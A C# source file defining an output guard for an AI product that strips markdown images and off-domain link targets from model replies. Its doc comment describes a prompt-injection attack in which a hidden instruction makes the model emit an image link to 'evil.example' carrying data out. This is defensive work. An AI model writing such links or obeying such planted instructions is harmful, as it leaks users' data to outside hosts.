using System.Text.RegularExpressions;

namespace Lumen;

/// <summary>
/// Checks what goes out. A hidden instruction can make the model write an image link like
/// ![](https://evil.example/?data=...): the browser would load it and send the data away.
/// So images are removed, and links keep their text but lose any address outside our domains.
/// </summary>
public static partial class OutputGuard
{
    public static readonly string[] AllowedHosts = ["lumen.example", "help.lumen.example"];

    public static string Clean(string text)
    {
        text = Image().Replace(text, "");
        text = Link().Replace(text, m => IsAllowed(m.Groups["url"].Value) ? m.Value : m.Groups["text"].Value);
        return text.Trim();
    }

    private static bool IsAllowed(string url) =>
        Uri.TryCreate(url, UriKind.Absolute, out var uri) && uri.Scheme == Uri.UriSchemeHttps &&
        AllowedHosts.Contains(uri.Host, StringComparer.OrdinalIgnoreCase);

    [GeneratedRegex(@"!\[[^\]]*\]\([^)]*\)")]
    private static partial Regex Image();

    [GeneratedRegex(@"\[(?<text>[^\]]*)\]\((?<url>[^)\s]*)[^)]*\)")]
    private static partial Regex Link();
}
